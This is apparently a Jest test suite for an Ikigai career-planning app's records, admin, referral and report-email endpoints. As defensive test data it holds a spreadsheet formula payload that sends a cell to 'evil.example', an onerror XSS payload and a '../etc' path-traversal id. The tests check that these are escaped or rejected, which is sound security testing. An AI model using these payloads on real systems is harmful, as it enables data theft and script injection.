import './ikigai-admin.env.js';
import {
  afterAll, beforeAll, beforeEach, expect, test,
} from '@jest/globals';

let server;
let base;
let clearMemoryRecords;
let resetRateLimit;
let setTestTransport;
let resetMailCache;

beforeAll(async () => {
  const { default: app } = await import('../api/index.js');
  ({ clearMemoryRecords } = await import('../utils/ikigai-records.js'));
  ({ resetRateLimit } = await import('../web/ikigai.js'));
  ({ setTestTransport, resetMailCache } = await import('../utils/ikigai-mailer.js'));
  server = app.listen(0);
  await new Promise((resolve) => { server.once('listening', resolve); });
  base = `http://127.0.0.1:${server.address().port}`;
});

afterAll(() => new Promise((resolve) => { server.close(resolve); }));

beforeEach(() => {
  clearMemoryRecords();
  resetRateLimit();
  setTestTransport(null);
  resetMailCache();
});

const RECORD = {
  id: 'abc123def456ghi789',
  startedAt: 1795300000000,
  step: 'plan',
  profile: {
    name: ' 王小明 ', contact: '0912-345-678', email: 'ming@example.com', consent: true, consentAt: 1795300100000,
  },
  items: [
    {
      text: '寫作',
      c: {
        love: true, good: true, need: true, paid: true,
      },
    },
    {
      text: '教學',
      c: {
        love: false, good: true, need: true, paid: false,
      },
    },
    { text: '', c: { love: true } },
  ],
  note: '想轉職',
  plan: {
    dirs: [{
      title: '文案企劃',
      main: true,
      s: {
        love: 5, good: 4, need: 9, paid: 3,
      },
    }],
    goals: { d30: '寫 4 篇文章', d90: '', y1: '' },
    actions: [{ text: '訪談 3 個人', h: 'd30', done: true }, { text: '做作品集', h: 'd90', done: false }],
  },
  insights: {
    careers: [{ name: '文案企劃', circles: ['love', 'good'] }], paths: [], skills: ['SEO'], weakest: 'paid',
  },
  ai: '',
  events: [{ t: 1795300000000, type: '前往', detail: '熱愛' }],
};

const ANALYSIS = {
  index: 72,
  level: '方向清楚，持續累積',
  balance: 88,
  abilities: [{ name: '教學引導', score: 100 }, { name: '文字內容', score: 75 }],
  careers: [{ name: '文案企劃', match: 83 }],
  strong: [{ name: '教學引導', use: '能把會的東西教給別人。' }],
  grow: [{ name: '商業行銷', tip: '試著賣出一個小東西。' }],
  assets: [{ text: '寫作', n: 4 }],
  priorities: [{ name: 'SEO', level: '優先' }],
  roadmap: [{
    title: '探索驗證期', when: '0～3 個月', goal: '確認方向', actions: ['訪談 2 位業內人士'],
  }],
  weeks: [{
    when: '第 1～2 週', title: '認識職業', tasks: ['列出 5 個職缺'], output: '職業需求對照表',
  }],
  habits: ['每天 30 分鐘練習'],
  risk: '收入還不穩定前不要裸辭。',
};

const post = (body) => fetch(`${base}/ikigai/records`, {
  method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body),
});
const admin = (path, opts = {}) => fetch(`${base}/ikigai/admin/api/${path}`, {
  ...opts, headers: { 'x-admin-password': 'test-admin-pass', ...(opts.headers || {}) },
});

test('POST /ikigai/records needs consent, a name and a contact', async () => {
  expect((await post({ ...RECORD, profile: { ...RECORD.profile, consent: false } })).status).toEqual(400);
  expect((await post({ ...RECORD, profile: { ...RECORD.profile, name: '' } })).status).toEqual(400);
  expect((await post({ ...RECORD, profile: { ...RECORD.profile, contact: '', email: '' } })).status).toEqual(400);
  expect((await post({ ...RECORD, id: '../etc' })).status).toEqual(400);
});

test('saved records show up in the admin list, detail and CSV', async () => {
  expect((await post(RECORD)).status).toEqual(200);
  const list = await (await admin('records')).json();
  expect(list.records).toHaveLength(1);
  const [row] = list.records;
  expect(row.name).toEqual('王小明');
  expect(row.center).toEqual(['寫作']);
  expect(row.mainDirection).toEqual('文案企劃');
  expect(row.actionsDone).toEqual(1);

  const { record } = await (await admin(`records/${RECORD.id}`)).json();
  expect(record.items).toHaveLength(2);
  expect(record.plan.dirs[0].s.need).toEqual(5);
  expect(record.events[0].type).toEqual('前往');

  const bytes = Buffer.from(await (await admin('export.csv')).arrayBuffer());
  // UTF-8 byte order mark, so Excel reads the Chinese text correctly.
  expect([...bytes.subarray(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
  const csv = bytes.toString('utf8');
  expect(csv).toContain('"王小明"');
  expect(csv).toContain('"0912-345-678"');
});

test('saving again updates the same record', async () => {
  await post(RECORD);
  await post({ ...RECORD, step: 'result', note: '改了' });
  const list = await (await admin('records')).json();
  expect(list.records).toHaveLength(1);
  expect(list.records[0].note).toEqual('改了');
});

test('admin API rejects a wrong or missing password', async () => {
  expect((await fetch(`${base}/ikigai/admin/api/records`)).status).toEqual(401);
  expect((await admin('records', { headers: { 'x-admin-password': 'nope' } })).status).toEqual(401);
});

test('admin can delete a record', async () => {
  await post(RECORD);
  expect((await admin(`records/${RECORD.id}`, { method: 'DELETE' })).status).toEqual(200);
  expect((await admin(`records/${RECORD.id}`)).status).toEqual(404);
});

test('GET /ikigai/admin serves the admin page', async () => {
  const res = await fetch(`${base}/ikigai/admin`);
  expect(res.status).toEqual(200);
  expect(res.headers.get('cache-control')).toContain('no-store');
  expect(await res.text()).toContain('<title>IKIGAI 後台</title>');
});

test('referrals are counted and named in the admin list', async () => {
  await post(RECORD);
  await post({
    ...RECORD, id: 'friend000000000001', profile: { ...RECORD.profile, name: '朋友' }, referredBy: RECORD.id, source: 'card',
  });
  const { records } = await (await admin('records')).json();
  const inviter = records.find((r) => r.id === RECORD.id);
  const friend = records.find((r) => r.id === 'friend000000000001');
  expect(inviter.referrals).toEqual(1);
  expect(friend.referrerName).toEqual('王小明');
  expect(friend.source).toEqual('card');
  const csv = Buffer.from(await (await admin('export.csv')).arrayBuffer()).toString('utf8');
  expect(csv).toContain('"推薦人"');
});

test('a record cannot refer itself', async () => {
  await post({ ...RECORD, referredBy: RECORD.id });
  const { records } = await (await admin('records')).json();
  expect(records[0].referredBy).toEqual('');
});

test('GET /ikigai/qrcode.js serves the QR library', async () => {
  const res = await fetch(`${base}/ikigai/qrcode.js`);
  expect(res.status).toEqual(200);
  expect(await res.text()).toContain('QR Code Generator');
});

test('GET /ikigai/referrals/:rid counts friends who left their details', async () => {
  const before = await (await fetch(`${base}/ikigai/referrals/${RECORD.id}`)).json();
  expect(before).toEqual({ count: 0, goal: 3, reward: expect.any(String) });
  await post(RECORD);
  await post({
    ...RECORD, id: 'friend000000000001', profile: { ...RECORD.profile, name: '朋友一' }, referredBy: RECORD.id,
  });
  await post({
    ...RECORD, id: 'friend000000000001', profile: { ...RECORD.profile, name: '朋友一' }, referredBy: RECORD.id, step: 'plan',
  });
  await post({
    ...RECORD, id: 'friend000000000002', profile: { ...RECORD.profile, name: '朋友二' }, referredBy: RECORD.id,
  });
  expect((await (await fetch(`${base}/ikigai/referrals/${RECORD.id}`)).json()).count).toEqual(2);
  await admin('records/friend000000000002', { method: 'DELETE' });
  expect((await (await fetch(`${base}/ikigai/referrals/${RECORD.id}`)).json()).count).toEqual(1);
});

const sendReport = (id) => fetch(`${base}/ikigai/report-email`, {
  method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ id }),
});

test('report email is off until mail is configured', async () => {
  expect(await (await fetch(`${base}/ikigai/mail-status`)).json()).toEqual({ enabled: false });
  await post(RECORD);
  expect((await sendReport(RECORD.id)).status).toEqual(503);
});

test('report email goes to the saved address with the full report', async () => {
  const sent = [];
  setTestTransport(async (m) => { sent.push(m); });
  expect((await sendReport(RECORD.id)).status).toEqual(404);
  await post({
    ...RECORD,
    insights: {
      ...RECORD.insights,
      careers: [{
        name: '文案企劃', circles: ['love', 'good'], skills: ['文案寫作', 'SEO'], items: ['寫作'],
      }],
      archetype: {
        name: '熱情創作者', tagline: '做喜歡的事時，你也做得特別好。', strengths: ['投入'], advice: '找出誰需要你的作品。',
      },
      analysis: ANALYSIS,
    },
  });
  const res = await sendReport(RECORD.id);
  expect(res.status).toEqual(200);
  expect(sent).toHaveLength(1);
  expect(sent[0].to).toEqual('ming@example.com');
  expect(sent[0].subject).toContain('王小明');
  expect(sent[0].subject).toContain('熱情創作者');
  expect(sent[0].html).toContain('要補足的能力');
  expect(sent[0].html).toContain('能力分析與排名');
  expect(sent[0].html).toContain('詳細生涯規劃');
  expect(sent[0].text).toContain('IKIGAI 契合指數：72/100');
  expect(sent[0].html).toContain('前 12 週詳細行動表');
  expect(sent[0].html).toContain(`ref=${RECORD.id}`);
  expect(sent[0].html).not.toContain('<script');
  // A second send right away is refused; the admin sees the status.
  expect((await sendReport(RECORD.id)).status).toEqual(429);
  const { mail } = await (await admin(`records/${RECORD.id}`)).json();
  expect(mail.count).toEqual(1);
  const { records } = await (await admin('records')).json();
  expect(records[0].mailedAt).toBeGreaterThan(0);
});

test('ability analysis is cleaned up, stored and shown to the consultant', async () => {
  await post({
    ...RECORD,
    insights: {
      ...RECORD.insights,
      analysis: {
        ...ANALYSIS, index: 250, abilities: [...ANALYSIS.abilities, { name: '', score: 5 }], roadmap: 'not a list', extra: 'dropped',
      },
    },
  });
  const { record } = await (await admin(`records/${RECORD.id}`)).json();
  const a = record.insights.analysis;
  expect(a.index).toEqual(100);
  expect(a.abilities).toEqual(ANALYSIS.abilities);
  expect(a.roadmap).toEqual([]);
  expect(a.weeks).toEqual(ANALYSIS.weeks);
  expect(a.extra).toBeUndefined();
  const { records } = await (await admin('records')).json();
  expect(records[0].fitIndex).toEqual(100);
  expect(records[0].topAbilities).toEqual(['教學引導', '文字內容']);
  const csv = Buffer.from(await (await admin('export.csv')).arrayBuffer()).toString('utf8');
  expect(csv).toContain('"教學引導、文字內容"');
});

test('report email escapes what visitors typed', async () => {
  const sent = [];
  setTestTransport(async (m) => { sent.push(m); });
  await post({ ...RECORD, items: [{ text: '<img src=x onerror=alert(1)>', c: { love: true, good: true } }] });
  await sendReport(RECORD.id);
  expect(sent[0].html).not.toContain('<img src=x');
  expect(sent[0].html).toContain('&lt;img src=x');
});

test('admin can save a sending account; the password is never returned', async () => {
  const put = (body) => admin('mail-settings', { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
  expect((await put({ user: 'not-an-email', pass: 'abcdabcdabcdabcd' })).status).toEqual(400);
  expect((await put({ user: 'me@gmail.com', pass: 'short' })).status).toEqual(400);
  expect((await fetch(`${base}/ikigai/admin/api/mail-settings`)).status).toEqual(401);

  const sent = [];
  setTestTransport(async (m) => { sent.push(m); });
  const res = await put({ user: 'Me@Gmail.com', pass: 'abcd efgh ijkl mnop', name: '小明顧問' });
  expect(res.status).toEqual(200);
  const settings = await (await admin('mail-settings')).json();
  expect(settings).toMatchObject({ user: 'me@gmail.com', name: '小明顧問', hasPass: true });
  expect(JSON.stringify(settings)).not.toContain('abcdefgh');

  const testMail = await admin('mail-test', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ to: 'me@gmail.com' }) });
  expect(testMail.status).toEqual(200);
  expect(sent[0].to).toEqual('me@gmail.com');

  expect((await admin('mail-settings', { method: 'DELETE' })).status).toEqual(200);
  expect((await (await admin('mail-settings')).json()).hasPass).toEqual(false);
});

// ---------- security: record ownership, email caps, CSV formulas ----------

const KEY = `${'k'.repeat(16)}0123456789abcdef`;
const OTHER_KEY = 'x'.repeat(32);

test('the first save with a write key claims the record; another key cannot overwrite it', async () => {
  expect((await post({ ...RECORD, key: KEY })).status).toEqual(200);
  const hijack = await post({ ...RECORD, key: OTHER_KEY, profile: { ...RECORD.profile, name: '冒名者', email: 'evil@example.com' } });
  expect(hijack.status).toEqual(403);
  expect((await post({ ...RECORD, profile: { ...RECORD.profile, name: '沒有金鑰' } })).status).toEqual(403);
  expect((await post({ ...RECORD, key: KEY, step: 'result' })).status).toEqual(200);
  const { record } = await (await admin(`records/${RECORD.id}`)).json();
  expect(record.profile.name).toEqual('王小明');
  expect(record.step).toEqual('result');
});

test('a record saved before write keys existed is claimed by the next save with a key', async () => {
  expect((await post(RECORD)).status).toEqual(200);
  expect((await post({ ...RECORD, key: KEY })).status).toEqual(200);
  expect((await post({ ...RECORD, key: OTHER_KEY })).status).toEqual(403);
});

test('report email needs the write key and only answers with a masked address', async () => {
  const sent = [];
  setTestTransport(async (m) => { sent.push(m); });
  await post({ ...RECORD, key: KEY });
  // Someone who only knows the id (it is in every invite link) cannot send it or learn the address.
  const stranger = await sendReport(RECORD.id);
  expect(stranger.status).toEqual(403);
  expect(JSON.stringify(await stranger.json())).not.toContain('ming@example.com');
  expect(sent).toHaveLength(0);
  const res = await fetch(`${base}/ikigai/report-email`, {
    method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ id: RECORD.id, key: KEY }),
  });
  expect(res.status).toEqual(200);
  expect((await res.json()).to).toEqual('mi***@example.com');
  expect(sent).toHaveLength(1);
});

test('one address gets at most IKIGAI_MAIL_PER_ADDRESS reports a day, however many records point at it', async () => {
  const sent = [];
  setTestTransport(async (m) => { sent.push(m); });
  const ids = ['spam00000000000001', 'spam00000000000002', 'spam00000000000003', 'spam00000000000004'];
  const results = await ids.reduce(async (prev, id) => {
    const done = await prev;
    await post({ ...RECORD, id, profile: { ...RECORD.profile, email: 'Victim@Example.com' } });
    return [...done, (await sendReport(id)).status];
  }, Promise.resolve([]));
  expect(results).toEqual([200, 200, 200, 429]);
  expect(sent).toHaveLength(3);
});

test('the CSV export keeps formulas as text', async () => {
  await post({ ...RECORD, profile: { ...RECORD.profile, name: '=HYPERLINK("https://evil.example/?"&E3,"open")' }, note: '+1+1' });
  const csv = Buffer.from(await (await admin('export.csv')).arrayBuffer()).toString('utf8');
  expect(csv).toContain('"\'=HYPERLINK(');
  expect(csv).not.toMatch(/(^|,)"=HYPERLINK/m);
  expect(csv).toContain('"\'+1+1"');
});

test('a malformed city header does not break saving', async () => {
  const res = await fetch(`${base}/ikigai/records`, {
    method: 'POST', headers: { 'Content-Type': 'application/json', 'x-vercel-ip-city': '%E0%A4%A' }, body: JSON.stringify(RECORD),
  });
  expect(res.status).toEqual(200);
});
